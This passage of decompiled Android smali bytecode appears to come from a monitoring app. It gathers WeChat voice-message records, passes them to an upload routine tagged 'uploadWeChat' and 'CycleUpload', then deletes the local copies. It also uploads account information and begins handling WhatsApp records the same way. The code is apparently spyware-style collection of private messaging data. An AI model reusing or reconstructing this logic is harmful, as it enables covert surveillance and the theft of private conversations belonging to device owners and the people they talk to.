    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 511
    .line 512
    .line 513
    move-result-object v3

    .line 514
    invoke-static {}, Lj1/k;->f()Z

    .line 515
    .line 516
    .line 517
    move-result v10

    .line 518
    if-eqz v10, :cond_d

    .line 519
    .line 520
    iget-object v10, v5, Lj1/u;->c:Ljava/lang/String;

    .line 521
    .line 522
    sget-object v12, Ll/c;->Q:Ljava/lang/String;

    .line 523
    .line 524
    invoke-virtual {v10, v12}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    .line 525
    .line 526
    .line 527
    move-result v10

    .line 528
    if-eqz v10, :cond_d

    .line 529
    .line 530
    const-string v10, "LocalVoiceMsgRecord"

    .line 531
    .line 532
    const-string v12, "LocalVoiceMsgRecord.txt"

    .line 533
    .line 534
    invoke-static {v7, v10, v3, v12}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 535
    .line 536
    .line 537
    goto :goto_8

    .line 538
    :cond_c
    move-object/from16 v20, v10

    .line 539
    .line 540
    move/from16 v22, v12

    .line 541
    .line 542
    :cond_d
    :goto_8
    const-wide/16 v23, 0x7d0

    .line 543
    .line 544
    cmp-long v3, v1, v23

    .line 545
    .line 546
    if-gez v3, :cond_f

    .line 547
    .line 548
    const/4 v3, 0x1

    .line 549
    sput-boolean v3, Lw/f;->g:Z

    .line 550
    .line 551
    invoke-static {}, Lj1/k;->f()Z

    .line 552
    .line 553
    .line 554
    move-result v3

    .line 555
    if-eqz v3, :cond_e

    .line 556
    .line 557
    const-string v3, "LocalVoiceMsgRecord"

    .line 558
    .line 559
    new-instance v6, Ljava/lang/StringBuilder;

    .line 560
    .line 561
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    .line 562
    .line 563
    .line 564
    const-string v10, "uploadWeChat V0. \n"

    .line 565
    .line 566
    invoke-virtual {v6, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 567
    .line 568
    .line 569
    invoke-virtual {v6, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 570
    .line 571
    .line 572
    const-string v10, " exist:"

    .line 573
    .line 574
    invoke-virtual {v6, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 575
    .line 576
    .line 577
    new-instance v10, Ljava/io/File;

    .line 578
    .line 579
    iget-object v11, v5, Lj1/u;->c:Ljava/lang/String;

    .line 580
    .line 581
    invoke-direct {v10, v11}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 582
    .line 583
    .line 584
    invoke-virtual {v10}, Ljava/io/File;->exists()Z

    .line 585
    .line 586
    .line 587
    move-result v10

    .line 588
    invoke-virtual {v6, v10}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 589
    .line 590
    .line 591
    const-string v10, " FileSize:"

    .line 592
    .line 593
    invoke-virtual {v6, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 594
    .line 595
    .line 596
    invoke-virtual {v6, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 597
    .line 598
    .line 599
    const-string v1, " auto_del donot upload.."

    .line 600
    .line 601
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 602
    .line 603
    .line 604
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 605
    .line 606
    .line 607
    move-result-object v1

    .line 608
    const-string v2, "LocalVoiceMsgRecord.txt"

    .line 609
    .line 610
    invoke-static {v7, v3, v1, v2}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 611
    .line 612
    .line 613
    :cond_e
    move-object/from16 v25, v4

    .line 614
    .line 615
    move-object v10, v5

    .line 616
    move-object/from16 v23, v13

    .line 617
    .line 618
    goto/16 :goto_9

    .line 619
    .line 620
    :cond_f
    invoke-static {v6}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 621
    .line 622
    .line 623
    move-result-object v3

    .line 624
    sget-object v10, Ll/e;->o:Ljava/lang/String;

    .line 625
    .line 626
    new-instance v1, Ljava/lang/StringBuilder;

    .line 627
    .line 628
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 629
    .line 630
    .line 631
    const-string v2, " wechat "

    .line 632
    .line 633
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 634
    .line 635
    .line 636
    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 637
    .line 638
    .line 639
    const-string v2, "\nvoice"

    .line 640
    .line 641
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 642
    .line 643
    .line 644
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 645
    .line 646
    .line 647
    move-result-object v12

    .line 648
    iget-object v2, v5, Lj1/u;->m:Ljava/lang/String;

    .line 649
    .line 650
    move-object/from16 v1, p1

    .line 651
    .line 652
    move-object/from16 v18, v2

    .line 653
    .line 654
    move-object/from16 v2, p0

    .line 655
    .line 656
    move-object/from16 v23, v13

    .line 657
    .line 658
    const/16 v13, 0x1e

    .line 659
    .line 660
    move-object/from16 v25, v4

    .line 661
    .line 662
    move-object v4, v10

    .line 663
    move-object v10, v5

    .line 664
    move-object v5, v12

    .line 665
    move-object v12, v6

    .line 666
    move-object/from16 v6, v18

    .line 667
    .line 668
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 669
    .line 670
    .line 671
    move-result v1

    .line 672
    sput-boolean v1, Lw/f;->g:Z

    .line 673
    .line 674
    invoke-static {}, Lj1/k;->f()Z

    .line 675
    .line 676
    .line 677
    move-result v1

    .line 678
    if-eqz v1, :cond_11

    .line 679
    .line 680
    new-instance v1, Ljava/lang/StringBuilder;

    .line 681
    .line 682
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 683
    .line 684
    .line 685
    invoke-static {}, Landroid/os/Environment;->getExternalStorageDirectory()Ljava/io/File;

    .line 686
    .line 687
    .line 688
    move-result-object v2

    .line 689
    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    .line 690
    .line 691
    .line 692
    move-result-object v2

    .line 693
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 694
    .line 695
    .line 696
    const-string v2, "/"

    .line 697
    .line 698
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 699
    .line 700
    .line 701
    sget-object v2, Landroid/os/Environment;->DIRECTORY_DOWNLOADS:Ljava/lang/String;

    .line 702
    .line 703
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 704
    .line 705
    .line 706
    const-string v2, "/ikm_logs/"

    .line 707
    .line 708
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 709
    .line 710
    .line 711
    const-string v2, "/voiceMsg/"

    .line 712
    .line 713
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 714
    .line 715
    .line 716
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 717
    .line 718
    .line 719
    move-result-object v1

    .line 720
    new-instance v2, Ljava/io/File;

    .line 721
    .line 722
    invoke-direct {v2, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 723
    .line 724
    .line 725
    invoke-virtual {v2}, Ljava/io/File;->exists()Z

    .line 726
    .line 727
    .line 728
    move-result v2

    .line 729
    if-nez v2, :cond_10

    .line 730
    .line 731
    new-instance v2, Ljava/io/File;

    .line 732
    .line 733
    invoke-direct {v2, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 734
    .line 735
    .line 736
    invoke-virtual {v2}, Ljava/io/File;->mkdirs()Z

    .line 737
    .line 738
    .line 739
    :cond_10
    new-instance v2, Ljava/lang/StringBuilder;

    .line 740
    .line 741
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 742
    .line 743
    .line 744
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 745
    .line 746
    .line 747
    iget-object v1, v10, Lj1/u;->d:Ljava/lang/String;

    .line 748
    .line 749
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 750
    .line 751
    .line 752
    const-string v1, ".txt"

    .line 753
    .line 754
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 755
    .line 756
    .line 757
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 758
    .line 759
    .line 760
    move-result-object v1

    .line 761
    invoke-static {v12}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 762
    .line 763
    .line 764
    move-result-object v2

    .line 765
    invoke-static {v7, v1, v2}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 766
    .line 767
    .line 768
    :cond_11
    if-lt v11, v13, :cond_13

    .line 769
    .line 770
    sget-object v1, Ll/c;->N:Ljava/lang/String;

    .line 771
    .line 772
    new-instance v2, Ljava/lang/StringBuilder;

    .line 773
    .line 774
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 775
    .line 776
    .line 777
    const-string v3, "LocalVoiceMsgRecord:upload. status "

    .line 778
    .line 779
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 780
    .line 781
    .line 782
    sget-boolean v3, Lw/f;->g:Z

    .line 783
    .line 784
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 785
    .line 786
    .line 787
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 788
    .line 789
    .line 790
    move-result-object v2

    .line 791
    invoke-static {v7, v1, v2}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 792
    .line 793
    .line 794
    goto :goto_9

    .line 795
    :cond_12
    move-object/from16 v25, v4

    .line 796
    .line 797
    move-object/from16 v20, v10

    .line 798
    .line 799
    move/from16 v22, v12

    .line 800
    .line 801
    move-object/from16 v23, v13

    .line 802
    .line 803
    move-object v10, v5

    .line 804
    :cond_13
    :goto_9
    new-instance v11, Ljava/lang/StringBuilder;

    .line 805
    .line 806
    const-string v1, ""

    .line 807
    .line 808
    invoke-direct {v11, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 809
    .line 810
    .line 811
    sget-boolean v1, Lw/f;->g:Z

    .line 812
    .line 813
    if-eqz v1, :cond_16

    .line 814
    .line 815
    new-instance v1, Ljava/io/File;

    .line 816
    .line 817
    iget-object v2, v10, Lj1/u;->c:Ljava/lang/String;

    .line 818
    .line 819
    invoke-direct {v1, v2}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 820
    .line 821
    .line 822
    invoke-virtual {v1}, Ljava/io/File;->exists()Z

    .line 823
    .line 824
    .line 825
    move-result v1

    .line 826
    if-eqz v1, :cond_14

    .line 827
    .line 828
    iget-object v1, v10, Lj1/u;->c:Ljava/lang/String;

    .line 829
    .line 830
    const-string v2, "icroMsg"

    .line 831
    .line 832
    invoke-virtual {v1, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    .line 833
    .line 834
    .line 835
    move-result v1

    .line 836
    if-nez v1, :cond_14

    .line 837
    .line 838
    new-instance v1, Ljava/io/File;

    .line 839
    .line 840
    iget-object v2, v10, Lj1/u;->c:Ljava/lang/String;

    .line 841
    .line 842
    invoke-direct {v1, v2}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 843
    .line 844
    .line 845
    invoke-virtual {v1}, Ljava/io/File;->delete()Z

    .line 846
    .line 847
    .line 848
    :cond_14
    new-instance v1, Ljava/lang/StringBuilder;

    .line 849
    .line 850
    new-instance v2, Ljava/lang/StringBuilder;

    .line 851
    .line 852
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 853
    .line 854
    .line 855
    const-string v3, "LocalMsgAuRRec v1:\nUpload1:"

    .line 856
    .line 857
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 858
    .line 859
    .line 860
    iget-object v3, v10, Lj1/u;->c:Ljava/lang/String;

    .line 861
    .line 862
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 863
    .line 864
    .line 865
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 866
    .line 867
    .line 868
    move-result-object v2

    .line 869
    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 870
    .line 871
    .line 872
    invoke-static {}, Lj1/k;->f()Z

    .line 873
    .line 874
    .line 875
    move-result v2

    .line 876
    if-eqz v2, :cond_15

    .line 877
    .line 878
    const-string v2, "CycleUpload"

    .line 879
    .line 880
    invoke-static {v1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 881
    .line 882
    .line 883
    move-result-object v3

    .line 884
    const-string v4, "AccUpload.txt"

    .line 885
    .line 886
    invoke-static {v7, v2, v3, v4}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 887
    .line 888
    .line 889
    :cond_15
    sget-object v2, Ll/c;->N:Ljava/lang/String;

    .line 890
    .line 891
    invoke-static {v1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 892
    .line 893
    .line 894
    move-result-object v1

    .line 895
    invoke-static {v7, v2, v1}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 896
    .line 897
    .line 898
    const-string v2, "WeChat"

    .line 899
    .line 900
    const-string v3, "RecType"

    .line 901
    .line 902
    sget-object v4, Lw/f;->f:Ljava/lang/String;

    .line 903
    .line 904
    const-string v5, "content"

    .line 905
    .line 906
    move-object v1, v9

    .line 907
    move-object/from16 v6, v16

    .line 908
    .line 909
    invoke-virtual/range {v1 .. v6}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 910
    .line 911
    .line 912
    move-object v6, v11

    .line 913
    goto :goto_a

    .line 914
    :cond_16
    sget-object v1, Ll/c;->N:Ljava/lang/String;

    .line 915
    .line 916
    const-string v2, "EndUPload_WeChat false."

    .line 917
    .line 918
    invoke-static {v7, v1, v2}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 919
    .line 920
    .line 921
    const/4 v1, 0x0

    .line 922
    sput-boolean v1, Lw/f;->g:Z

    .line 923
    .line 924
    goto/16 :goto_f

    .line 925
    .line 926
    :cond_17
    move-object/from16 v25, v4

    .line 927
    .line 928
    move-object/from16 v20, v10

    .line 929
    .line 930
    move/from16 v22, v12

    .line 931
    .line 932
    move-object/from16 v23, v13

    .line 933
    .line 934
    move-object v10, v5

    .line 935
    move-object v12, v6

    .line 936
    :goto_a
    iget-object v1, v10, Lj1/u;->m:Ljava/lang/String;

    .line 937
    .line 938
    const-string v2, "1"

    .line 939
    .line 940
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 941
    .line 942
    .line 943
    move-result v1

    .line 944
    move/from16 v11, v21

    .line 945
    .line 946
    if-eqz v1, :cond_1f

    .line 947
    .line 948
    if-nez v11, :cond_1a

    .line 949
    .line 950
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->length()I

    .line 951
    .line 952
    .line 953
    move-result v1

    .line 954
    if-lez v1, :cond_18

    .line 955
    .line 956
    invoke-static {v6}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 957
    .line 958
    .line 959
    move-result-object v3

    .line 960
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 961
    .line 962
    new-instance v1, Ljava/lang/StringBuilder;

    .line 963
    .line 964
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 965
    .line 966
    .line 967
    const-string v2, " wechat "

    .line 968
    .line 969
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 970
    .line 971
    .line 972
    move-object/from16 v10, v25

    .line 973
    .line 974
    invoke-virtual {v1, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 975
    .line 976
    .line 977
    const-string v2, "\n"

    .line 978
    .line 979
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 980
    .line 981
    .line 982
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 983
    .line 984
    .line 985
    move-result-object v5

    .line 986
    const-string v6, "1"

    .line 987
    .line 988
    move-object/from16 v1, p1

    .line 989
    .line 990
    move-object/from16 v2, p0

    .line 991
    .line 992
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 993
    .line 994
    .line 995
    move-result v1

    .line 996
    sput-boolean v1, Lw/f;->g:Z

    .line 997
    .line 998
    goto :goto_b

    .line 999
    :cond_18
    move-object/from16 v10, v25

    .line 1000
    .line 1001
    :goto_b
    new-instance v1, Ljava/lang/StringBuilder;

    .line 1002
    .line 1003
    const-string v2, ""

    .line 1004
    .line 1005
    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1006
    .line 1007
    .line 1008
    sget-boolean v2, Lw/f;->g:Z

    .line 1009
    .line 1010
    if-eqz v2, :cond_19

    .line 1011
    .line 1012
    :goto_c
    move-object v2, v1

    .line 1013
    :goto_d
    move-object v6, v10

    .line 1014
    goto :goto_e

    .line 1015
    :cond_19
    const/4 v1, 0x0

    .line 1016
    sput-boolean v1, Lw/f;->g:Z

    .line 1017
    .line 1018
    goto :goto_f

    .line 1019
    :cond_1a
    move-object/from16 v10, v25

    .line 1020
    .line 1021
    sget-boolean v1, Lw/f;->g:Z

    .line 1022
    .line 1023
    if-eqz v1, :cond_20

    .line 1024
    .line 1025
    rem-int/lit16 v5, v11, 0x3e8

    .line 1026
    .line 1027
    if-nez v5, :cond_1b

    .line 1028
    .line 1029
    if-lt v11, v15, :cond_1c

    .line 1030
    .line 1031
    :cond_1b
    add-int/lit8 v1, v15, -0x1

    .line 1032
    .line 1033
    if-ne v11, v1, :cond_20

    .line 1034
    .line 1035
    :cond_1c
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->length()I

    .line 1036
    .line 1037
    .line 1038
    move-result v1

    .line 1039
    if-lez v1, :cond_1d

    .line 1040
    .line 1041
    invoke-static {v6}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 1042
    .line 1043
    .line 1044
    move-result-object v3

    .line 1045
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 1046
    .line 1047
    new-instance v1, Ljava/lang/StringBuilder;

    .line 1048
    .line 1049
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 1050
    .line 1051
    .line 1052
    const-string v2, " wechat "

    .line 1053
    .line 1054
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1055
    .line 1056
    .line 1057
    invoke-virtual {v1, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1058
    .line 1059
    .line 1060
    const-string v2, "\n"

    .line 1061
    .line 1062
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1063
    .line 1064
    .line 1065
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 1066
    .line 1067
    .line 1068
    move-result-object v5

    .line 1069
    const-string v6, "1"

    .line 1070
    .line 1071
    move-object/from16 v1, p1

    .line 1072
    .line 1073
    move-object/from16 v2, p0

    .line 1074
    .line 1075
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 1076
    .line 1077
    .line 1078
    move-result v1

    .line 1079
    sput-boolean v1, Lw/f;->g:Z

    .line 1080
    .line 1081
    :cond_1d
    new-instance v1, Ljava/lang/StringBuilder;

    .line 1082
    .line 1083
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 1084
    .line 1085
    .line 1086
    sget-boolean v2, Lw/f;->g:Z

    .line 1087
    .line 1088
    if-eqz v2, :cond_1e

    .line 1089
    .line 1090
    goto :goto_c

    .line 1091
    :cond_1e
    const/4 v1, 0x0

    .line 1092
    sput-boolean v1, Lw/f;->g:Z

    .line 1093
    .line 1094
    goto :goto_f

    .line 1095
    :cond_1f
    move-object/from16 v10, v25

    .line 1096
    .line 1097
    :cond_20
    move-object v2, v6

    .line 1098
    goto :goto_d

    .line 1099
    :goto_e
    add-int/lit8 v5, v11, 0x1

    .line 1100
    .line 1101
    move-object/from16 v10, v20

    .line 1102
    .line 1103
    move/from16 v12, v22

    .line 1104
    .line 1105
    move-object/from16 v13, v23

    .line 1106
    .line 1107
    const/4 v11, 0x0

    .line 1108
    goto/16 :goto_4

    .line 1109
    .line 1110
    :goto_f
    invoke-virtual {v14}, Ljava/util/Vector;->size()I

    .line 1111
    .line 1112
    .line 1113
    move-result v1

    .line 1114
    if-lez v1, :cond_3

    .line 1115
    .line 1116
    sget-boolean v1, Lw/f;->g:Z

    .line 1117
    .line 1118
    if-eqz v1, :cond_3

    .line 1119
    .line 1120
    const/4 v10, 0x0

    .line 1121
    invoke-virtual {v14, v10}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 1122
    .line 1123
    .line 1124
    move-result-object v1

    .line 1125
    check-cast v1, Lj1/u;

    .line 1126
    .line 1127
    iget-object v4, v1, Lj1/u;->d:Ljava/lang/String;

    .line 1128
    .line 1129
    sget-object v1, Ll/c;->N:Ljava/lang/String;

    .line 1130
    .line 1131
    new-instance v2, Ljava/lang/StringBuilder;

    .line 1132
    .line 1133
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 1134
    .line 1135
    .line 1136
    const-string v3, "updataAccoundini ->"

    .line 1137
    .line 1138
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1139
    .line 1140
    .line 1141
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1142
    .line 1143
    .line 1144
    const-string v3, "-->"

    .line 1145
    .line 1146
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1147
    .line 1148
    .line 1149
    move-object/from16 v3, v23

    .line 1150
    .line 1151
    iget-object v5, v3, Ll/b;->a:Ljava/lang/String;

    .line 1152
    .line 1153
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1154
    .line 1155
    .line 1156
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 1157
    .line 1158
    .line 1159
    move-result-object v2

    .line 1160
    invoke-static {v7, v1, v2}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 1161
    .line 1162
    .line 1163
    const-string v2, "Account"

    .line 1164
    .line 1165
    const-string v5, "Upload"

    .line 1166
    .line 1167
    const-string v6, "account"

    .line 1168
    .line 1169
    iget-object v11, v3, Ll/b;->a:Ljava/lang/String;

    .line 1170
    .line 1171
    move-object v1, v9

    .line 1172
    move-object v3, v5

    .line 1173
    move-object v5, v6

    .line 1174
    move-object v6, v11

    .line 1175
    invoke-virtual/range {v1 .. v6}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 1176
    .line 1177
    .line 1178
    :goto_10
    add-int/lit8 v12, v22, 0x1

    .line 1179
    .line 1180
    move-object v1, v14

    .line 1181
    move-object/from16 v10, v20

    .line 1182
    .line 1183
    const/4 v11, 0x0

    .line 1184
    goto/16 :goto_3

    .line 1185
    .line 1186
    :goto_11
    :try_start_3
    invoke-static {}, Lj1/k;->f()Z

    .line 1187
    .line 1188
    .line 1189
    move-result v2

    .line 1190
    if-eqz v2, :cond_21

    .line 1191
    .line 1192
    invoke-virtual {v1}, Ljava/lang/Throwable;->printStackTrace()V

    .line 1193
    .line 1194
    .line 1195
    :cond_21
    sget-object v1, Ll/c;->N:Ljava/lang/String;

    .line 1196
    .line 1197
    const-string v2, "EndUPload_WeChat."

    .line 1198
    .line 1199
    invoke-static {v7, v1, v2}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 1200
    .line 1201
    .line 1202
    const-string v1, ""
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 1203
    .line 1204
    monitor-exit v8

    .line 1205
    return-object v1

    .line 1206
    :goto_12
    monitor-exit v8

    .line 1207
    throw v1
.end method

.method public static v(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 24

    .line 1
    move-object/from16 v6, p3

    .line 2
    .line 3
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 4
    .line 5
    .line 6
    move-result v0

    .line 7
    const-string v7, ""

    .line 8
    .line 9
    if-nez v0, :cond_0

    .line 10
    .line 11
    return-object v7

    .line 12
    :cond_0
    new-instance v14, Ln1/c;

    .line 13
    .line 14
    invoke-direct {v14, v6}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 15
    .line 16
    .line 17
    invoke-static/range {p3 .. p3}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 18
    .line 19
    .line 20
    invoke-static {}, Ln1/f;->m0()Ljava/lang/String;

    .line 21
    .line 22
    .line 23
    move-result-object v0

    .line 24
    const-string v1, "whatsapp"

    .line 25
    .line 26
    invoke-virtual {v14, v1, v0, v7}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 27
    .line 28
    .line 29
    move-result-object v15

    .line 30
    invoke-virtual {v15}, Ljava/util/Vector;->size()I

    .line 31
    .line 32
    .line 33
    move-result v13

    .line 34
    const/4 v12, 0x0

    .line 35
    move-object v8, v0

    .line 36
    move-object v9, v7

    .line 37
    const/4 v11, 0x0

    .line 38
    :goto_0
    if-ge v11, v13, :cond_11

    .line 39
    .line 40
    invoke-virtual {v15, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 41
    .line 42
    .line 43
    move-result-object v0

    .line 44
    move-object v5, v0

    .line 45
    check-cast v5, Lj1/u;

    .line 46
    .line 47
    iget-object v0, v5, Lj1/u;->m:Ljava/lang/String;

    .line 48
    .line 49
    const-string v1, "-1"

    .line 50
    .line 51
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 52
    .line 53
    .line 54
    move-result v0

    .line 55
    if-eqz v0, :cond_1

    .line 56
    .line 57
    :goto_1
    move/from16 v23, v13

    .line 58
    .line 59
    move v13, v11

    .line 60
    move/from16 v11, v23

    .line 61
    .line 62
    goto/16 :goto_9

    .line 63
    .line 64
    :cond_1
    new-instance v0, Ljava/lang/StringBuilder;

    .line 65
    .line 66
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 67
    .line 68
    .line 69
    new-instance v4, Ljava/lang/ref/WeakReference;

    .line 70
    .line 71
    invoke-direct {v4, v0}, Ljava/lang/ref/WeakReference;-><init>(Ljava/lang/Object;)V

    .line 72
    .line 73
    .line 74
    iget-object v1, v5, Lj1/u;->m:Ljava/lang/String;

    .line 75
    .line 76
    const-string v3, "1"

    .line 77
    .line 78
    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 79
    .line 80
    .line 81
    move-result v1

    .line 82
    const-string v2, "\n"

    .line 83
    .line 84
